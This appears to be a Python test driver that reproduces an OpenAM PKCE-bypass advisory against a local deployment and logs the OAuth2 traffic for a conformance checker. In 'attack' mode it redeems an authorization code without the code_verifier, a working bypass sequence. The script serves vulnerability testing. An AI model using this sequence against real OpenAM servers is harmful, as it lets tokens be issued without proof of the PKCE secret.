#!/usr/bin/env python3
"""One run of the OpenAM PKCE-bypass case (GHSA-4v2w-2wqp-mc85 / CVE-2026-48717, requirements I8/I9).
Deployment: official openidentityplatform/openam image, embedded config, one confidential OAuth2 client
(client_secret_post, scope 'profile' only to avoid the HS256 id_token path). codeVerifierEnforced is left at
its shipped default (off). The driver plays the browser (resource owner = amadmin) and the client.
Recorded: the authorization request (POST consent carrying code_challenge) -> User-Agent listener; the token
request -> Client listener.
conforming: authorize with code_challenge S256, token WITH the matching code_verifier.
attack (the advisory): authorize with code_challenge S256, token WITHOUT code_verifier (missing-parameter path).
usage: run_openam.py <jar> <model.json> <label> <port> <mode> <n> <admin_session> <client_id> <client_secret>"""
import base64, hashlib, json, os, re, socket, subprocess, sys, time
import urllib.error, urllib.parse, urllib.request
HERE = os.path.dirname(os.path.abspath(__file__))
UA, CL = 13112, 13113
REDIRECT = "http://localhost:13111/cb"
VER = "msc-verifier-aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k):
        return None


def op(port):
    return urllib.request.build_opener(urllib.request.ProxyHandler({"http": f"http://127.0.0.1:{port}"}), NoRedirect())


def call(o, url, data=None, headers=None):
    r = urllib.request.Request(url, data=data, headers=headers or {}, method="POST" if data is not None else "GET")
    try:
        x = o.open(r, timeout=30); return x.status, x.headers, x.read().decode("utf8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.headers, e.read().decode("utf8", "replace")


def config(port):
    base = f"localhost:{port}"
    form = ["application/x-www-form-urlencoded"]
    return {"protocol": "OIDC", "sessionId": "heavy2-openam", "webapp": "", "eventLog": "events.jsonl",
            "keepAnomalous": True, "defaultSource": "User-Agent", "listeners": {str(UA): "User-Agent", str(CL): "Client"},
            "endpoints": [{"actor": "AS", "host": base, "path": "/openam/oauth2/authorize", "methods": ["GET", "POST"], "contentTypes": form},
                          {"actor": "AS", "host": base, "path": "/openam/oauth2/access_token", "methods": ["POST"], "contentTypes": form}],
            "labels": [{"label": "AuthRequest", "generic": "Request", "path": "/openam/oauth2/authorize",
                        "mandatoryParams": ["response_type", "client_id", "redirect_uri"]},
                       {"label": "AuthResponse", "generic": "Response", "path": "/openam/oauth2/authorize", "requiredParams": ["Location"]},
                       {"label": "TokenRequest", "generic": "Request", "path": "/openam/oauth2/access_token", "mandatoryParams": ["grant_type"]},
                       {"label": "TokenResponse", "generic": "Response", "path": "/openam/oauth2/access_token", "mandatoryParams": ["access_token"]}],
            "redact": ["code", "access_token", "id_token", "refresh_token", "client_secret", "code_verifier", "token"],
            "metadata": ["response_type", "client_id", "redirect_uri", "scope", "state", "code", "grant_type",
                         "code_challenge", "code_challenge_method", "code_verifier", "client_secret",
                         "access_token", "refresh_token", "token_type", "error", "error_description", "Location"]}


def port_open(port):
    s = socket.socket(); s.settimeout(0.3)
    try:
        s.connect(("127.0.0.1", port)); return True
    except OSError:
        return False
    finally:
        s.close()


def flow(port, sess, cid, secret, mode):
    base = f"http://localhost:{port}"
    chal = base64.urlsafe_b64encode(hashlib.sha256(VER.encode()).digest()).rstrip(b"=").decode()
    # OAuth params in the query (as the XUI consent form submits them); only the consent decision in the body
    query = {"client_id": cid, "response_type": "code", "redirect_uri": REDIRECT, "scope": "profile",
             "code_challenge": chal, "code_challenge_method": "S256"}
    au = base + "/openam/oauth2/authorize?" + urllib.parse.urlencode(query)
    # fetch the consent page out of band to read the per-request csrf token it embeds (OpenAM validates it)
    direct = urllib.request.build_opener(urllib.request.ProxyHandler({}), NoRedirect())
    _, _, page = call(direct, au, headers={"Cookie": "iPlanetDirectoryPro=" + sess})
    mcsrf = re.search(r'csrf:\s*"([^"]+)"', page)
    csrf = mcsrf.group(1) if mcsrf else sess
    body = {"decision": "allow", "csrf": csrf, "scope": "profile"}
    st, h, _ = call(op(UA), au,
                    urllib.parse.urlencode(body).encode(),
                    {"Content-Type": "application/x-www-form-urlencoded", "Cookie": "iPlanetDirectoryPro=" + sess})
    m = re.search(r"[?&]code=([^&]+)", h.get("Location", ""))
    steps = [["authorize", st, "code" if m else "no_code"]]
    if not m:
        return {"mode": mode, "steps": steps}
    code = urllib.parse.unquote(m.group(1))
    tf = {"grant_type": "authorization_code", "code": code, "redirect_uri": REDIRECT, "client_id": cid, "client_secret": secret}
    if mode == "conforming":
        tf["code_verifier"] = VER
    st, _, b = call(op(CL), base + "/openam/oauth2/access_token",
                    urllib.parse.urlencode(tf).encode(), {"Content-Type": "application/x-www-form-urlencoded"})
    try:
        err = json.loads(b).get("error", "")
    except ValueError:
        err = ""
    steps.append(["token", st, "token_issued" if '"access_token"' in b else "no_token", err])
    return {"mode": mode, "steps": steps}


def main():
    jar, model, label, port, mode, n, sess, cid, secret = sys.argv[1:10]
    jar = os.path.abspath(jar); model = os.path.abspath(model)
    run = os.path.join(HERE, "runs", f"{label}-{mode}-{n}")
    os.makedirs(run, exist_ok=True)
    json.dump(config(int(port)), open(os.path.join(run, "config.json"), "w"), indent=1)
    log = open(os.path.join(run, "proxy.log"), "w")
    proxy = subprocess.Popen(["java", "-cp", jar, "eu.fbk.msclogger.StandaloneProxy", "config.json"], cwd=run, stdout=log, stderr=subprocess.STDOUT)
    try:
        for _ in range(150):
            if port_open(UA) and port_open(CL):
                break
            time.sleep(0.1)
        else:
            raise SystemExit("proxy did not start")
        summary = flow(int(port), sess, cid, secret, mode)
        json.dump(summary, open(os.path.join(run, "driver-summary.json"), "w"))
        time.sleep(1.0)
    finally:
        proxy.terminate(); proxy.wait(timeout=20); log.close()
    subprocess.run(["java", "-cp", jar, "eu.fbk.msclogger.conformance.Checker", model, "events.jsonl", "--json", "checker-report.json"],
                   cwd=run, stdout=subprocess.DEVNULL, stderr=subprocess.STDOUT)
    rep = json.load(open(os.path.join(run, "checker-report.json")))[0]
    print(os.path.basename(run), summary["steps"][-1], sorted({v["code"] for v in rep.get("violations", [])}),
          {c["id"]: c["status"] for c in rep["constraints"] if c["id"] in ("I8", "I9")}, flush=True)


if __name__ == "__main__":
    main()
